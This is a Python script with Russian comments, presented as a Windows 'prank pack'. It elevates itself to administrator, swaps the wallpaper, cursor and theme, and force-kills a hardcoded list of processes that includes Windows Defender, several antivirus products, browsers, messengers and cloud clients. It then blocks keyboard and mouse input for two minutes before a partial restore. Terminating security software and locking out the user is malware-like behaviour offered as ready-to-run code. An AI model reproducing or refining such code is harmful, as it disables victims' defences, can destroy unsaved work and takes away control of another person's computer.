# ============================================================
# PRANK PACK: Auto-Restore + Kill All Background Apps
# 
# ТРЕБОВАНИЯ: pip install pywin32 keyboard pillow
# ВАЖНО: Запускать от имени Администратора.
# ============================================================

import tkinter as tk
from tkinter import messagebox
import win32gui
import win32con
import win32api
import ctypes
import time
import threading
import random
import os
import sys
import subprocess
import winsound
import winreg
from PIL import Image, ImageTk

try:
    import keyboard
    HAS_KEYBOARD = True
except ImportError:
    HAS_KEYBOARD = False

# ==================== КОНФИГУРАЦИЯ ====================
LOCK_DURATION = 120 # 2 минуты блокировки
BASE_DIR = os.path.dirname(os.path.abspath(sys.argv[0]))
CURSOR_FILE = os.path.join(BASE_DIR, "my_cursor.cur")

# =====================================================

def log(msg):
    print(f"[*] {msg}")

# --- ПОИСК КАРТИНКИ ---
def find_image():
    try:
        for f in os.listdir(BASE_DIR):
            if f.endswith(('.py', '.mp3', '.json', '.txt', '.exe', '.dll', '.bat', '.cmd', '.cur')):
                continue
            try:
                full_path = os.path.join(BASE_DIR, f)
                if os.path.isfile(full_path):
                    Image.open(full_path).verify()
                    return full_path
            except: pass
    except: pass
    return None

# --- 1. СМЕНА ОБОЕВ ---
def set_wallpaper(image_path):
    log("Setting wallpaper...")
    if not image_path: return
    try:
        path = os.path.abspath(image_path)
        ctypes.windll.user32.SystemParametersInfoW(0x0014, 0, path, 3)
        log(f"[+] Wallpaper changed to {os.path.basename(image_path)}")
    except Exception as e: log(f"[-] Wallpaper error: {e}")

# --- 2. СМЕНА КУРСОРА ---
def set_custom_cursor(image_path):
    log("Setting custom cursor...")
    if not image_path: return
    try:
        img = Image.open(image_path)
        img = img.resize((64, 64), Image.Resampling.LANCZOS)
        img.save(CURSOR_FILE, format='ICO') 
        
        h_cursor = ctypes.windll.user32.LoadCursorFromFileW(CURSOR_FILE)
        if h_cursor:
            ctypes.windll.user32.SetSystemCursor(h_cursor, 32512)
            log(f"[+] Custom cursor set from {os.path.basename(image_path)}")
    except Exception as e: log(f"[-] Cursor conversion error: {e}")

# --- 3. УБИЙСТВО ВСЕХ ПРИЛОЖЕНИЙ В ФОНЕ ---
def kill_background_apps():
    log("Killing background apps...")
    # Расширенный список процессов
    targets = [
        "MsMpEng.exe", "NisSrv.exe", "SecurityHealthService.exe", # Defender
        "avastui.exe", "avp.exe", "kavfs.exe", "avgui.exe", "avastsvc.exe", "avgnt.exe", # Сторонние АВ
        "chrome.exe", "firefox.exe", "opera.exe", "msedge.exe", "brave.exe", # Браузеры
        "Discord.exe", "Telegram.exe", "steam.exe", "steamwebhelper.exe", # Мессенджеры/Стим
        "OneDrive.exe", "Dropbox.exe", "GoogleDriveFS.exe", # Облака
        "SearchIndexer.exe", "RuntimeBroker.exe" # Системные
    ]
    for proc in targets:
        try:
            # /F - принудительно, /T - убить дочерние процессы
            subprocess.run(f"taskkill /F /T /IM {proc}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except: pass
    log("[+] Background apps killed.")

# --- 4. СМЕНА ТЕМЫ ---
def set_blue_theme():
    log("Setting blue theme...")
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Themes\Personalize", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "AppsUseLightTheme", 0, winreg.REG_DWORD, 0)
        winreg.SetValueEx(key, "SystemUsesLightTheme", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(key)
        
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\DWM", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "AccentColor", 0, winreg.REG_DWORD, 0x00FF0000)
        winreg.SetValueEx(key, "ColorPrevalence", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x001A, 0, 0)
        log("[+] Blue theme applied.")
    except Exception as e: log(f"[-] Theme error: {e}")

# --- 5. ВОССТАНОВЛЕНИЕ ВСЕГО ---
def restore_system():
    log("Restoring system...")
    # Восстанавливаем курсор
    try:
        ctypes.windll.user32.SystemParametersInfoW(0x0057, 0, None, 0) 
        log("[+] Cursor restored.")
    except: pass
    
    # Возвращаем черные обои (или стандартные)
    # (Если знаешь путь к стандартным обоям, вставь его сюда)
    try:
        # Пример стандартных обоев Windows 10
        default_wallpaper = r"C:\Windows\Web\Wallpaper\Windows\img0.jpg"
        if os.path.exists(default_wallpaper):
            ctypes.windll.user32.SystemParametersInfoW(0x0014, 0, default_wallpaper, 3)
            log("[+] Wallpaper restored to default.")
    except: pass
    
    # Возвращаем светлую тему (или стандартную)
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Themes\Personalize", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "AppsUseLightTheme", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "SystemUsesLightTheme", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x001A, 0, 0)
        log("[+] Light theme restored.")
    except: pass

# --- 6. БЛОКИРОВКА ---
def lock_input(seconds):
    log(f"Locking input for {seconds} seconds...")
    if HAS_KEYBOARD:
        try: keyboard.hook(lambda e: False)
        except: pass

    def mouse_blocker():
        end_time = time.time() + seconds
        while time.time() < end_time:
            try:
                win32api.mouse_event(win32con.MOUSEEVENTF_LEFTUP, 0, 0, 0, 0)
                win32api.mouse_event(win32con.MOUSEEVENTF_RIGHTUP, 0, 0, 0, 0)
                time.sleep(0.01)
            except: pass
    threading.Thread(target=mouse_blocker, daemon=True).start()
    
    # Блокировка длится указанное время
    time.sleep(seconds)
    
    if HAS_KEYBOARD:
        try: keyboard.unhook_all()
        except: pass
    log("[+] Input unlocked.")

# --- ОСНОВНОЙ СЦЕНАРИЙ ---
if __name__ == "__main__":
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
    except:
        is_admin = False

    if not is_admin:
        log("[-] ERROR: Run as Administrator!")
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        sys.exit()

    log("=== PRANK PACK STARTED ===")

    img_path = find_image()
    
    # 1. Ставим обои и курсор
    if img_path:
        set_wallpaper(img_path)
        set_custom_cursor(img_path)

    # 2. Убиваем фоновые приложения
    kill_background_apps()
    
    # 3. Меняем тему
    set_blue_theme()

    # 4. Блокируем ввод на 2 минуты
    lock_input(LOCK_DURATION)

    # 5. Восстанавливаем всё обратно
    restore_system()

    log("=== PRANK PACK FINISHED ===")
    input("Press Enter to exit...")